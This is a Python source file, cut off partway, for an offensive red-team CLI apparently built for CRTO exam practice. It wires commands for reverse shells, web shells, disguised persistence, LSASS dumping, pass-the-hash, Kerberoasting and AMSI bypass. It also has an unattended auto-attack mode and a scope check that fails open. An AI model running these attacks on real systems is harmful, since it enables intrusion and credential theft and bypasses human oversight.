#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🤖 CRTO AI助手模組
專為CRTO認證考試設計的智能輔助工具

功能特點:
- 基於規則的智能建議系統
- MITRE ATT&CK技術對應
- 真實可用的腳本生成
- 考試策略指導
"""

import os
import sys
import json
import time
import argparse
from pathlib import Path
from datetime import datetime
from typing import Dict, List, Optional, Any
import subprocess

# 專案根目錄與 tools/（kali_orchestrator 等）
_ROOT = Path(__file__).resolve().parent
sys.path.insert(0, str(_ROOT))
_tools = _ROOT / "tools"
if _tools.is_dir():
    sys.path.insert(0, str(_tools))

from validators import json_validate
from evidence import writer as evidence_writer
from rich.panel import Panel
from rich.console import Console
from crto_red_team_assistant import (
    NetworkScanner, WebAnalyzer, OSINTAnalyzer, 
    PayloadGenerator, PoCManager, PersistenceManager,
    AISuggestionEngine, PrivilegeEscalationChecker,
    CredentialDumper, LateralMovement, LootManager, KerberosAttacker,
    InternalRecon, Evasion
)

PROMPT_ROOT = _ROOT / "prompts"
SCHEMA_ROOT = _ROOT / "schemas"


class CRTOAIAssistant:
    """CRTO AI助手 - 基於規則的智能系統"""

    def __init__(self):
        self.repo_root = Path(__file__).parent.resolve()
        self.prompts_dir = self.repo_root / "prompts"
        self.schemas_dir = self.repo_root / "schemas"
        self.artifacts_dir = self.repo_root / "artifacts"
        self.scripts_dir = self.repo_root / "scripts"
        self.profiles_dir = self.repo_root / "profiles"
        self.artifacts_dir.mkdir(exist_ok=True)
        self.profiles_dir.mkdir(exist_ok=True)

    def load_profile(self, profile_name: str) -> Dict[str, Any]:
        """載入指定的 Profile JSON 檔案。"""
        if not profile_name.endswith('.json'):
            profile_name += '.json'
        
        profile_path = self.profiles_dir / profile_name
        if not profile_path.exists():
            print(f"[!] 警告: Profile 文件 '{profile_path}' 不存在。將使用預設參數。")
            return {}
        
        try:
            return json.loads(profile_path.read_text())
        except json.JSONDecodeError as e:
            print(f"[!] 錯誤: 解析 Profile 文件 '{profile_path}' 失敗: {e}")
            return {}

    def run(self):
        """設定並執行 CLI"""
        parser = argparse.ArgumentParser(description="CRTO AI 助手 CLI")
        subparsers = parser.add_subparsers(dest="cmd", required=True, help="子命令")

        # `scan` command
        p_scan = subparsers.add_parser("scan", help="執行網路掃描")
        p_scan.add_argument("target", help="目標 IP, 域名, 或 CIDR 範圍")
        p_scan.add_argument("--profile", default="default", help="要使用的操作 Profile (例如, default, stealthy)")
        p_scan.add_argument("--ports", help="指定掃描的端口 (例如 '80,443', '1-1000')")
        p_scan.add_argument("--interactive", action="store_true", help="掃描後進入互動式攻擊工作流模式。")
        p_scan.add_argument("--auto", action="store_true", help="啟用自動化攻擊模式，AI 將自動判斷並執行步驟。")
        
        # `web` command group
        p_web = subparsers.add_parser("web", help="執行 Web 應用程式偵察")
        web_subparsers = p_web.add_subparsers(dest="web_cmd", required=True, help="Web 子命令")
        
        p_web_dirs = web_subparsers.add_parser("enum-dirs", help="爆破網站目錄")
        p_web_dirs.add_argument("url", help="目標網站的基礎 URL (例如 'http://example.com')")
        p_web_dirs.add_argument("--profile", default="default", help="要使用的操作 Profile")
        
        p_web_subs = web_subparsers.add_parser("enum-subs", help="列舉子網域")
        p_web_subs.add_argument("domain", help="目標域名 (例如 'example.com')")
        p_web_subs.add_argument("--profile", default="default", help="要使用的操作 Profile")
        
        p_web_admin = web_subparsers.add_parser("find-admin", help="尋找後臺管理面板")
        p_web_admin.add_argument("url", help="目標網站的基礎 URL")
        p_web_admin.add_argument("--profile", default="default", help="要使用的操作 Profile")
        
        p_web_extract = web_subparsers.add_parser("extract-info", help="從頁面提取敏感資訊")
        p_web_extract.add_argument("url", help="目標頁面的完整 URL")
        
        p_web_detect_shell = web_subparsers.add_parser("detect-shells", help="掃描已知的 Web Shell 路徑")
        p_web_detect_shell.add_argument("url", help="目標網站的基礎 URL")
        p_web_detect_shell.add_argument("--profile", default="default", help="要使用的操作 Profile")

        # `osint` command group
        p_osint = subparsers.add_parser("osint", help="執行公開來源情報蒐集")
        osint_subparsers = p_osint.add_subparsers(dest="osint_cmd", required=True, help="OSINT 子命令")

        p_osint_whois = osint_subparsers.add_parser("whois", help="查詢 Whois 註冊資訊")
        p_osint_whois.add_argument("domain", help="目標域名")

        p_osint_dns = osint_subparsers.add_parser("dns", help="查詢 DNS 紀錄")
        p_osint_dns.add_argument("domain", help="目標域名")

        p_osint_cert = osint_subparsers.add_parser("cert", help="查詢 SSL/TLS 憑證資訊")
        p_osint_cert.add_argument("domain", help="目標域名或主機")

        # `listen` command
        p_listen = subparsers.add_parser("listen", help="啟動 TCP 接聽器來接收反向 Shell")
        p_listen.add_argument("--lhost", default="0.0.0.0", help="要監聽的主機 IP (預設: 0.0.0.0)")
        p_listen.add_argument("--lport", required=True, type=int, help="要監聽的端口")

        # `payload` command group
        p_payload = subparsers.add_parser("payload", help="生成常用攻擊荷載")
        payload_subparsers = p_payload.add_subparsers(dest="payload_cmd", required=True, help="Payload 子命令")

        p_gen_revshell = payload_subparsers.add_parser("gen-revshell", help="生成反向 Shell")
        p_gen_revshell.add_argument("--lhost", required=True, help="你的監聽 IP (LHOST)")
        p_gen_revshell.add_argument("--lport", required=True, type=int, help="你的監聽端口 (LPORT)")
        p_gen_revshell.add_argument("--type", choices=['python', 'bash', 'powershell'], default='python', help="Shell 類型")

        p_gen_webshell = payload_subparsers.add_parser("gen-webshell", help="生成 Web Shell")
        p_gen_webshell.add_argument("--type", choices=['php', 'aspx', 'jsp'], default='php', help="Web Shell 語言類型")

        # `exploit` command group
        p_exploit = subparsers.add_parser("exploit", help="管理並執行 PoC 漏洞利用腳本")
        exploit_subparsers = p_exploit.add_subparsers(dest="exploit_cmd", required=True, help="Exploit 子命令")

        p_exploit_reg = exploit_subparsers.add_parser("register", help="註冊一個新的 PoC 腳本")
        p_exploit_reg.add_argument("name", help="為此 PoC 指定一個唯一的名稱")
        p_exploit_reg.add_argument("path", help="PoC 腳本的路徑 (例如, lab_only/pocs/example_poc.py)")
        p_exploit_reg.add_argument("--desc", default="", help="對此 PoC 的簡短描述")

        exploit_subparsers.add_parser("list", help="列出所有已註冊的 PoC")

        p_exploit_run = exploit_subparsers.add_parser("run", help="執行一個已註冊的 PoC")
        p_exploit_run.add_argument("name", help="要執行的 PoC 名稱")
        p_exploit_run.add_argument("poc_args", nargs=argparse.REMAINDER, help="傳遞給 PoC 腳本的參數 (例如 --target x.x.x.x)")

        # `show` command
        p_show = subparsers.add_parser("show", help="顯示 LLM 提示模板")
        p_show.add_argument("task", choices=["prioritize", "report", "opsec", "bh_paths", "enum", "runbook", "reverse", "blue_nids"])
        
        # `schema` command
        p_schema = subparsers.add_parser("schema", help="顯示對應 JSON Schema 路徑")
        p_schema.add_argument("task", choices=["prioritize", "opsec", "bh_paths", "enum", "runbook", "blue_nids"])

        # `export` command
        p_export = subparsers.add_parser("export", help="將模板輸出到 artifacts/")
        p_export.add_argument("task", choices=["prioritize", "report", "opsec", "bh_paths", "enum", "runbook", "reverse", "blue_nids"])
        p_export.add_argument("--filename", help="輸出檔名")

        # `template` command
        p_tpl = subparsers.add_parser("template", help="輸出多類比賽/考試模板")
        p_tpl.add_argument("kind", choices=["web", "pwn", "reverse", "api", "kerberos", "ctf", "crto"])
        p_tpl.add_argument("--target", help="目標 IP/URL/Binary")
        p_tpl.add_argument("--domain", help="目標域")
        p_tpl.add_argument("--cms", default=None, help="Web - CMS 類型")
        p_tpl.add_argument("--server", default=None, help="Web - 伺服器類型")
        p_tpl.add_argument("--lang", default=None, help="Web - 語言")
        p_tpl.add_argument("--outdir", default=str(self.artifacts_dir), help="輸出目錄")

        # `exec` command
        p_exec = subparsers.add_parser("exec", help="受控執行命令")
        p_exec.add_argument("--cmd", help="單條命令")
        p_exec.add_argument("--cmd-file", help="命令清單檔")
        p_exec.add_argument("--allow", default="whatweb,ffuf,nmap,gobuster", help="白名單，逗號分隔")
        p_exec.add_argument("--rps", type=float, help="每秒請求數")
        p_exec.add_argument("--jitter", help="抖動範圍 (e.g., 10-30%%)")
        p_exec.add_argument("--profile", default=str(self.profiles_dir / "ctf.json"), help="Profile 設定檔")
        p_exec.add_argument("--dry-run", action="store_true", help="僅列印不執行")
        p_exec.add_argument("--confirm", action="store_true", help="執行前需確認")

        # `plan` command
        p_plan = subparsers.add_parser("plan", help="一鍵工作流：模板→提示→[LLM]→驗證→證據")
        p_plan.add_argument("kind", choices=["web", "pwn", "reverse", "api", "kerberos", "ctf", "crto"])
        p_plan.add_argument("--profile", choices=["ctf", "prolab", "cert", "adlab"], default="ctf")
        p_plan.add_argument("--target", help="目標 IP/URL/Binary")
        p_plan.add_argument("--domain", help="目標域")
        p_plan.add_argument("--cms", default="Generic", help="Web - CMS 類型")
        p_plan.add_argument("--server", default="Apache", help="Web - 伺服器類型")
        p_plan.add_argument("--lang", default="PHP", help="Web - 語言")
        p_plan.add_argument("--os", default="Linux", help="Pwn/Reverse - 目標 OS")
        p_plan.add_argument("--vuln_type", default="SQLi", help="目標弱點類型 (e.g., SQLi, LFI, Stack Buffer Overflow)")
        p_plan.add_argument("--exploit_concept", default="", help="PoC 概念 (e.g., AS-REP Roasting)")
        p_plan.add_argument("--with-llm", action="store_true", help="啟用 LLM 輔助生成")
        p_plan.add_argument("--outdir", default=str(self.artifacts_dir), help="輸出目錄")

        # =================================================================
        # Persist 指令
        # =================================================================
        p_persist = subparsers.add_parser("persist", help="在目標上建立持久化")
        persist_subparsers = p_persist.add_subparsers(dest="persist_cmd", required=True)
        
        # Persist - add-regkey
        p_persist_reg = persist_subparsers.add_parser("add-regkey", help="使用登錄檔 Run 鍵新增持久化")
        p_persist_reg.add_argument("--key-name", required=True, help="要新增的登錄檔鍵名 (例如 'Windows Defender Update')")
        p_persist_reg.add_argument("--payload-path", required=True, help="要在目標上執行的 payload 的完整路徑 (例如 'C:\\Users\\Public\\implant.ps1')")

        # Persist - add-service
        p_persist_service = persist_subparsers.add_parser("add-service", help="建立一個惡意服務以實現持久化 (需要系統管理員權限)")
        p_persist_service.add_argument("--service-name", required=True, help="服務的內部名稱 (例如 'SysCoreSvc')")
        p_persist_service.add_argument("--display-name", required=True, help="服務在 UI 中顯示的名稱 (例如 'System Core Service')")
        p_persist_service.add_argument("--bin-path", required=True, help="指向您的 payload/implant 執行檔的完整路徑。")

        # =================================================================
        # Privesc 指令
        # =================================================================
        p_privesc = subparsers.add_parser("privesc", help="在目標上檢查權限提升向量")
        privesc_subparsers = p_privesc.add_subparsers(dest="privesc_cmd", required=True)
        
        # Privesc - check-unquoted-paths
        privesc_subparsers.add_parser("check-unquoted-paths", help="檢查未引號的服務路徑漏洞")

        # Privesc - search-files
        p_privesc_search = privesc_subparsers.add_parser("search-files", help="在目標系統上搜尋包含敏感關鍵字的設定檔")
        p_privesc_search.add_argument("--drive", default="C:\\", help="要搜尋的磁碟機 (例如 'C:\\' 或 'D:\\')")
        
        # Privesc - check-always-installed
        privesc_subparsers.add_parser("check-always-installed", help="檢查 AlwaysInstallElevated 登錄檔項")

        # Privesc - check-writable-services
        privesc_subparsers.add_parser("check-writable-services", help="檢查當前用戶是否有權限修改服務")

        # Privesc - search-reg-backups
        privesc_subparsers.add_parser("search-reg-backups", help="搜尋 SAM/SYSTEM 登錄檔 Hive 的備份")
        
        # Privesc - list-stored-creds
        privesc_subparsers.add_parser("list-stored-creds", help="列出 Windows 憑證管理器中儲存的憑證")

        # --- 憑證指令 ---
        p_creds = subparsers.add_parser('creds', help='[後滲透] 執行憑證攻擊相關操作。')
        creds_subparsers = p_creds.add_subparsers(dest='creds_cmd', required=True)
        # LSASS Dump
        p_creds_dump_lsass = creds_subparsers.add_parser('dump-lsass', help='生成傾印 LSASS 記憶體的指令。')
        p_creds_dump_lsass.add_argument('--output', type=str, default='C:\\Windows\\Temp\\lsass.dmp', help='在目標上儲存 dump 檔案的路徑。')

        # --- 橫向移動指令 ---
        lateral_parser = subparsers.add_parser('lateral', help='[後滲透] 執行橫向移動技術。')
        lateral_subparsers = lateral_parser.add_subparsers(dest='lateral_command', required=True)
        # WMIC Exec
        lat_wmic = lateral_subparsers.add_parser('wmic-exec', help='使用 WMIC 執行遠端指令 (需要明文密碼)。')
        lat_wmic.add_argument('--target-ip', required=True, help='目標電腦的 IP 位址。')
        lat_wmic.add_argument('--username', required=True, help='用於驗證的使用者名稱 (例如: DOMAIN\\user)。')
        lat_wmic.add_argument('--password', required=True, help='用於驗證的明文密碼。')
        lat_wmic.add_argument('--command', required=True, help='要在遠端電腦上執行的指令。')
        # PTH WMI Exec
        lat_pth_wmi = lateral_subparsers.add_parser('pth-wmi', help='使用 Pass-the-Hash (WMI) 獲取遠端互動式 Shell。')
        lat_pth_wmi.add_argument('--target-ip', required=True, help='目標電腦的 IP 位址。')
        lat_pth_wmi.add_argument('--username', required=True, help='用於驗證的使用者名稱。')
        lat_pth_wmi.add_argument('--ntlm-hash', required=True, help='使用者的 NTLM 雜湊。')
        lat_pth_wmi.add_argument('--domain', default="", help='目標網域 (可選)。')

        # --- 戰利品管理指令 ---
        loot_parser = subparsers.add_parser('loot', help='[管理] 管理獲取的戰利品 (憑證、雜湊、筆記)。')
        loot_subparsers = loot_parser.add_subparsers(dest='loot_command', required=True)

        # Add Credential
        loot_add_cred = loot_subparsers.add_parser('add-cred', help='新增一條明文憑證到戰利品資料庫。')
        loot_add_cred.add_argument('--username', required=True, help='使用者名稱。')
        loot_add_cred.add_argument('--password', required=True, help='明文密碼。')
        loot_add_cred.add_argument('--host', default="N/A", help='來源主機 IP 或名稱。')
        loot_add_cred.add_argument('--notes', default="", help='相關筆記。')

        # Add Hash
        loot_add_hash = loot_subparsers.add_parser('add-hash', help='新增一條 NTLM 雜湊到戰利品資料庫。')
        loot_add_hash.add_argument('--username', required=True, help='使用者名稱。')
        loot_add_hash.add_argument('--ntlm-hash', required=True, help='NTLM 雜湊。')
        loot_add_hash.add_argument('--host', default="N/A", help='來源主機 IP 或名稱。')
        loot_add_hash.add_argument('--notes', default="", help='相關筆記。')
        
        # Add Note
        loot_add_note = loot_subparsers.add_parser('add-note', help='新增一條通用筆記。')
        loot_add_note.add_argument('--note', required=True, help='筆記內容。')
        loot_add_note.add_argument('--host', default="N/A", help='相關主機 IP 或名稱。')
        loot_add_note.add_argument('--notes', default="", help='額外筆記/標籤。')

        # Show Loot
        loot_show = loot_subparsers.add_parser('show', help='顯示所有已儲存的戰利品。')

        # --- Kerberos 攻擊指令 ---
        kerberos_parser = subparsers.add_parser('kerberos', help='[AD] 執行 Kerberos 相關攻擊。')
        kerberos_subparsers = kerberos_parser.add_subparsers(dest='kerberos_command', required=True)

        # Kerberoasting
        k_roast = kerberos_subparsers.add_parser('roast', help='執行 Kerberoasting 攻擊以獲取服務帳戶 TGS 票證。')
        k_roast.add_argument('--dc-ip', required=True, help='網域控制器的 IP 位址。')
        k_roast.add_argument('--domain', required=True, help='目標網域 (例如: corp.local)。')
        k_roast.add_argument('--username', required=True, help='用於驗證的網域使用者名稱。')
        k_roast.add_argument('--output-file', default="kerberoast_hashes.txt", help='儲存可破解雜湊的輸出檔案名。')
        
        # 互斥的驗證參數組
        auth_group = k_roast.add_mutually_exclusive_group(required=True)
        auth_group.add_argument('--password', help='用於驗證的明文密碼。')
        auth_group.add_argument('--ntlm-hash', help='用於驗證的 NTLM 雜湊。')

        # --- 內部偵察指令 ---
        recon_parser = subparsers.add_parser('recon', help='[情報蒐集] 執行內部網路枚舉。')
        recon_subparsers = recon_parser.add_subparsers(dest='recon_command', required=True)
        recon_subparsers.add_parser('list-users', help='列出所有域使用者。')
        recon_subparsers.add_parser('list-admins', help='列出所有域管理員。')
        recon_subparsers.add_parser('list-computers', help='列出所有域電腦。')
        recon_subparsers.add_parser('check-local-admins', help='檢查本機管理員群組成員。')
        r_find_shares = recon_subparsers.add_parser('find-shares', help='發現網路上或特定主機的共享資料夾。')
        r_find_shares.add_argument('--host', default="", help='要查詢的特定主機 (可選)。')

        # --- [新增] Evasion 指令 ---
        p_evasion = subparsers.add_parser("evasion", help="[隱匿] 生成用於繞過防禦的 payloads。")
        evasion_subparsers = p_evasion.add_subparsers(dest="evasion_cmd", required=True)
        evasion_subparsers.add_parser("gen-amsi-bypass", help="生成一個 PowerShell AMSI 繞過 one-liner。")

        args = parser.parse_args()
        
        handler_map = {
            "scan": self.handle_scan,
            "web": self.handle_web,
            "osint": self.handle_osint,
            "listen": self.handle_listen,
            "payload": self.handle_payload,
            "exploit": self.handle_exploit,
            "show": self.handle_show,
            "schema": self.handle_schema,
            "export": self.handle_export,
            "template": self.handle_template,
            "exec": self.handle_exec,
            "plan": self.handle_plan,
            "persist": self.handle_persist,
            "privesc": self.handle_privesc,
            "creds": self.handle_creds,
            "lateral": self.handle_lateral,
            "loot": self.handle_loot,
            "kerberos": self.handle_kerberos,
            "recon": self.handle_recon,
            "evasion": self.handle_evasion,
        }
        
        # 高風險命令須 scope 授權
        HIGH_RISK = {"payload", "evasion", "persist", "lateral", "loot", "creds", "kerberos", "privesc", "listen", "exploit"}
        if args.cmd in HIGH_RISK:
            try:
                from scope_guard import require_scope
                ok, msg = require_scope(f"高風險命令 {args.cmd}")
                if not ok:
                    print(f"[!] {msg}")
                    return
            except ImportError:
                pass  # scope_guard 不存在時不阻擋（向後相容）
        handler = handler_map.get(args.cmd)
        if handler:
            handler(args)
        else:
            parser.print_help()

    def handle_scan(self, args: argparse.Namespace):
        """處理網路掃描命令，並增加互動式工作流模式。"""
        try:
            from rich.table import Table
            from rich.console import Console
            from rich.panel import Panel
            from rich.prompt import Confirm
            console = Console()
            
            profile_data = self.load_profile(args.profile)
            scan_profile = profile_data.get("network_scan", {})

            # --- 初始掃描（本機 nmap 或 Kali 內建 fallback）---
            scan_results = None
            try:
                scanner = NetworkScanner()
                scan_results = scanner.run_scan(
                    target=args.target,
                    ports=args.ports,
                    nmap_options=scan_profile.get("nmap_options", "-sV -sC"),
                    nmap_timing_template=scan_profile.get("nmap_timing_template", "T4")
                )
            except EnvironmentError:
                # 本機無 nmap，嘗試使用內建 Kali 環境
                console.print("[yellow]本機未安裝 nmap，嘗試使用內建 Kali 環境...[/yellow]")
                try:
                    from kali_orchestrator import scan_with_kali_fallback
                    scan_results = scan_with_kali_fallback(
                        args.target,
                        nmap_options=scan_profile.get("nmap_options", "-sV -sC"),
                        nmap_timing=scan_profile.get("nmap_timing_template", "T4")
                    )
                    if scan_results.get('hosts'):
                        console.print("[green]✓ 已透過 Kali 環境完成掃描[/green]")
                except ImportError:
                    console.print("[red]請安裝 WSL Kali 或 Docker，或執行: pip install python-nmap[/red]")
                    return

            ai_engine = AISuggestionEngine()
            
            if scan_results and scan_results.get('hosts'):
                for host_results in scan_results['hosts']:
                    console.print(f"\n[bold green]掃描報告: {host_results.get('address')} ({host_results.get('hostname')}) - 狀態: {host_results.get('state')}[/bold green]")
                    table = Table(title=f"開放端口")
                    table.add_column("端口", justify="center", style="cyan")
                    table.add_column("狀態", justify="center", style="green")
                    table.add_column("服務", style="magenta")
                    table.add_column("版本", style="yellow")
                    
                    if host_results.get('ports'):
                        for port_info in host_results.get('ports', []):
                            table.add_row(
                                str(port_info.get('port_id')),
                                port_info.get('state'),
                                port_info.get('service'),
                                port_info.get('version', 'N/A')
                            )
                        console.print(table)
                    else:
                        console.print("[dim]未發現開放端口。[/dim]")
            else:
                console.print("[yellow]⚠️ 掃描未返回任何主機結果。[/yellow]")

            # =================================================================
            # 新增: AI 建議引擎
            # =================================================================
            console.print("\n[bold yellow]🧠 正在分析掃描結果並生成建議...[/bold yellow]")
            suggestions = ai_engine.generate_suggestions(scan_results)
            
            suggestion_text = "\n".join(f"• {s}" for s in suggestions)
            
            console.print(
                Panel(
                    suggestion_text,
                    title="[bold cyan]💡 AI 攻擊建議[/bold cyan]",
                    border_style="cyan",
                    expand=False
                )
            )

            # --- [新功能] 互動式工作流 ---
            host_results = (scan_results['hosts'][0] if scan_results and scan_results.get('hosts') else {})
            if args.interactive and suggestions:
                console.print("\n[bold yellow]🤖 進入互動式攻擊工作流...[/bold yellow]")
                
                # 將建議轉換為可操作的指令
                actionable_suggestions = self._parse_suggestions_to_actions(suggestions, host_results.get('address'))

                for i, action in enumerate(actionable_suggestions):
                    console.print(f"\n[bold cyan]👉 建議操作 #{i+1}:[/bold cyan]")
                    console.print(f"   [dim]指令:[/dim] [code]{action['command']}[/code]")
                    console.print(f"   [dim]理由:[/dim] {action['reason']}")
                    
                    if Confirm.ask(f"[bold]是否執行此操作？[/bold]"):
                        self._execute_action(action)
            elif args.auto and suggestions:
                console.print("\n[bold red]🚨 進入全自動攻擊模式！AI 將自主決策並執行操作。[/bold red]")
                self._auto_attack_workflow(suggestions, host_results)

        except ImportError:
            print("[!] 錯誤: rich 模組未安裝。請執行 `pip install rich`。")
        except EnvironmentError as e:
            print(f"[!] 錯誤: {e}")
        except Exception as e:
            print(f"[!] 發生未知錯誤: {e}")

    def _parse_suggestions_to_actions(self, suggestions: List[str], host_ip: Optional[str]) -> List[Dict]:
        """將 AI 生成的文本建議解析為結構化的、可執行的命令。"""
        actions = []
        for sug in suggestions:
            # 偵察
            if "列出所有域使用者" in sug:
                actions.append({"type": "recon", "command": "recon list-users", "reason": sug})
            elif "列出所有域管理員" in sug:
                actions.append({"type": "recon", "command": "recon list-admins", "reason": sug})
            elif "列出所有域電腦" in sug:
                actions.append({"type": "recon", "command": "recon list-computers", "reason": sug})
            elif "檢查本機管理員群組成員" in sug:
                actions.append({"type": "recon", "command": f"recon check-local-admins", "reason": sug})
            elif "尋找網路上或特定主機的共享資料夾" in sug:
                actions.append({"type": "recon", "command": f"recon find-shares --host {host_ip}", "reason": sug})
            
            # 權限提升
            elif "檢查未引號的服務路徑漏洞" in sug:
                actions.append({"type": "privesc", "command": "privesc check-unquoted-paths", "reason": sug})
            elif "搜尋包含敏感關鍵字的設定檔" in sug and host_ip:
                # 需要從建議中解析磁碟機, 這裡簡化為 C:\
                actions.append({"type": "privesc", "command": f"privesc search-files --drive C:\\", "reason": sug})
            elif "檢查 AlwaysInstallElevated" in sug:
                actions.append({"type": "privesc", "command": "privesc check-always-installed", "reason": sug})
            elif "檢查當前用戶是否有權限修改服務" in sug:
                actions.append({"type": "privesc", "command": "privesc check-writable-services", "reason": sug})
            elif "搜尋 SAM/SYSTEM 登錄檔 Hive 的備份" in sug:
                actions.append({"type": "privesc", "command": "privesc search-reg-backups", "reason": sug})
            elif "列出 Windows 憑證管理器中儲存的憑證" in sug:
                actions.append({"type": "privesc", "command": "privesc list-stored-creds", "reason": sug})
            
            # 憑證存取
            elif "生成傾印 LSASS 記憶體的指令" in sug:
                actions.append({"type": "creds", "command": f"creds dump-lsass --output C:\\Windows\\Temp\\lsass.dmp", "reason": sug})
            
            # Kerberos 攻擊
            elif "執行 Kerberoasting 攻擊" in sug and host_ip:
                # 這裡需要更複雜的解析來獲取 dc-ip, domain, username, password/hash
                # 為了演示，我們假設這些資訊會被自動或從其他來源獲取
                # TODO: 實現更智能的參數提取
                pass
            
            # 橫向移動
            elif "使用 WMIC 執行遠端指令" in sug and host_ip:
                # TODO: 實現更智能的參數提取: target-ip, username, password, command
                pass
            elif "使用 Pass-the-Hash (WMI) 獲取遠端互動式 Shell" in sug and host_ip:
                # TODO: 實現更智能的參數提取: target-ip, username, ntlm-hash, domain
                pass
            
            # 持久化
            elif "建立一個惡意服務以實現持久化" in sug:
                # TODO: 實現更智能的參數提取: service-name, display-name, bin-path
                pass
            
            # 防禦繞過
            elif "生成一個 PowerShell AMSI 繞過 one-liner" in sug:
                actions.append({"type": "evasion", "command": "evasion gen-amsi-bypass", "reason": sug})

            # 漏洞利用
            elif "exploit" in sug and "run" in sug:
                # 舊的 exploit 解析邏輯
                parts = sug.split("'")
                if len(parts) > 1:
                    command_part = parts[1]
                    actions.append({
                        "type": "exploit",
                        "command": command_part,
                        "reason": sug
                    })
        return actions

    def _execute_action(self, action: Dict):
        """執行一個結構化的動作。"""
        console = Console()
        action_type = action.get("type")
        command_str = action['command']
        console.print(f"\n[bold green]🚀 正在執行:[/bold green] [code]{command_str}[/code]")
        
        try:
            # 將字符串命令分割成 `crto_ai_assistant.py` 能理解的參數
            parts = command_str.split()
            main_cmd = parts[0]
            sub_cmd = parts[1] if len(parts) > 1 else None

            if action_type == "exploit":
                # 針對 exploit run 命令的特殊處理
                exploit_name = parts[2]
                poc_args_list = parts[3:]
                exploit_args = argparse.Namespace(
                    exploit_cmd='run', 
                    name=exploit_name, 
                    poc_args=poc_args_list
                )
                self.handle_exploit(exploit_args)
            elif action_type == "persist":
                # 解析 persist 命令的參數
                if sub_cmd == "add-regkey":
                    key_name_idx = parts.index("--key-name") + 1
                    payload_path_idx = parts.index("--payload-path") + 1
                    persist_args = argparse.Namespace(
                        persist_cmd=sub_cmd,
                        key_name=parts[key_name_idx].strip('\''),
                        payload_path=parts[payload_path_idx].strip('\'')
                    )
                    self.handle_persist(persist_args)
                elif sub_cmd == "add-service":
                    service_name_idx = parts.index("--service-name") + 1
                    display_name_idx = parts.index("--display-name") + 1
                    bin_path_idx = parts.index("--bin-path") + 1
                    persist_args = argparse.Namespace(
                        persist_cmd=sub_cmd,
                        service_name=parts[service_name_idx].strip('\''),
                        display_name=parts[display_name_idx].strip('\''),
                        bin_path=parts[bin_path_idx].strip('\'')
                    )
                    self.handle_persist(persist_args)
            elif action_type == "privesc":
                # Privesc 命令通常沒有太多複雜參數，直接調用
                privesc_args = argparse.Namespace(privesc_cmd=sub_cmd, drive="C:\\") # 假設 drive 預設 C:\
                if sub_cmd == "search-files":
                    if "--drive" in parts: # 如果有指定 drive
                        drive_idx = parts.index("--drive") + 1
                        privesc_args.drive = parts[drive_idx].strip('\'')
                self.handle_privesc(privesc_args)
            elif action_type == "creds":
                # Creds 命令通常沒有太多複雜參數，直接調用
                creds_args = argparse.Namespace(creds_cmd=sub_cmd, output="C:\\Windows\\Temp\\lsass.dmp") # 假設 output 預設
                if sub_cmd == "dump-lsass":
                    if "--output" in parts:
                        output_idx = parts.index("--output") + 1
                        creds_args.output = parts[output_idx].strip('\'')
                self.handle_creds(creds_args)
            elif action_type == "lateral":
                # TODO: 實現 lateral 命令的參數解析和調用
                console.print("[yellow]Lateral Movement 自動執行尚未完全實現。[/yellow]")
                pass
            elif action_type == "kerberos":
                # TODO: 實現 kerberos 命令的參數解析和調用
                console.print("[yellow]Kerberos Attack 自動執行尚未完全實現。[/yellow]")
                pass
            elif action_type == "recon":
                # Recon 命令通常沒有太多複雜參數，直接調用
                recon_args = argparse.Namespace(recon_command=sub_cmd, host="")
                if sub_cmd == "find-shares":
                    if "--host" in parts:
                        host_idx = parts.index("--host") + 1
                        recon_args.host = parts[host_idx].strip('\'')
                self.handle_recon(recon_args)
            elif action_type == "evasion":
                # Evasion 命令通常沒有複雜參數
                evasion_args = argparse.Namespace(evasion_cmd=sub_cmd)
                self.handle_evasion(evasion_args)
            else:
                # 對於其他無法直接映射到 handle_* 的命令，退回到 subprocess
                subprocess.run([sys.executable, str(Path(__file__).resolve())] + parts, check=True)
                
        except Exception as e:
            console.print(f"[bold red]執行失敗: {e}[/bold red]")

    def _auto_attack_workflow(self, suggestions: List[str], host_results: Dict[str, Any]):
        """自動化攻擊工作流，AI 將自主決策並執行操作。"""
        console = Console()
        console.print("\n[bold yellow]🤖 自動化攻擊工作流開始...[/bold yellow]")
        
        target_ip = host_results.get('address')
        if not target_ip:
            console.print("[bold red]錯誤: 無法從掃描結果獲取目標 IP。自動化攻擊中止。[/bold red]")
            return

        actionable_suggestions = self._parse_suggestions_to_actions(suggestions, target_ip)

        if not actionable_suggestions:
            console.print("[yellow]沒有可執行的新建議。自動化攻擊結束。[/yellow]")
            return

        for i, action in enumerate(actionable_suggestions):
            console.print(f"\n[bold cyan]👉 自動執行建議 #{i+1}:[/bold cyan]")
            console.print(f"   [dim]指令:[/dim] [code]{action['command']}[/code]")
            console.print(f"   [dim]理由:[/dim] {action['reason']}")
            self._execute_action(action)
            # 在每個操作後等待一小段時間，模擬真實操作並給予觀察時間
            time.sleep(2)

        console.print("\n[bold green]🎉 自動化攻擊工作流完成！[/bold green]")

    def handle_web(self, args: argparse.Namespace):
        """處理 Web 偵察命令"""
        try:
            from rich.table import Table
            from rich.console import Console
            from rich.panel import Panel
            console = Console()
            analyzer = WebAnalyzer()
            
            profile_data = self.load_profile(args.profile)
            recon_profile = profile_data.get("web_recon", {})

            if args.web_cmd == "enum-dirs":
                results = analyzer.bruteforce_directories(base_url=args.url, **recon_profile)
                if results:
                    table = Table(title=f"發現的目錄/文件 - {args.url}")
                    table.add_column("URL", style="cyan")
                    table.add_column("狀態碼", style="magenta", justify="center")
                    table.add_column("大小 (Bytes)", style="green", justify="right")
                    for item in results:
                        table.add_row(item['url'], str(item['status']), str(item['size']))
                    console.print(table)

            elif args.web_cmd == "enum-subs":
                results = analyzer.enumerate_subdomains(domain=args.domain, **recon_profile)
                if results:
                    table = Table(title=f"發現的子網域 - {args.domain}")
                    table.add_column("子網域", style="cyan")
                    table.add_column("頁面標題", style="green")
                    for item in results:
                        table.add_row(item['subdomain'], item['title'])
                    console.print(table)

            elif args.web_cmd == "find-admin":
                results = analyzer.find_admin_panels(base_url=args.url, **recon_profile)
                if results:
                    table = Table(title=f"發現的潛在後臺 - {args.url}")
                    table.add_column("URL", style="cyan")
                    table.add_column("狀態碼", style="magenta", justify="center")
                    table.add_column("頁面標題", style="green")
                    for item in results:
                        table.add_row(item['url'], str(item['status']), item['title'])
                    console.print(table)
            
            elif args.web_cmd == "extract-info":
                # extract-info 比較不具攻擊性，暫時不套用隱匿 profile
                results = analyzer.extract_sensitive_info(url=args.url)
                if any(results.values()):
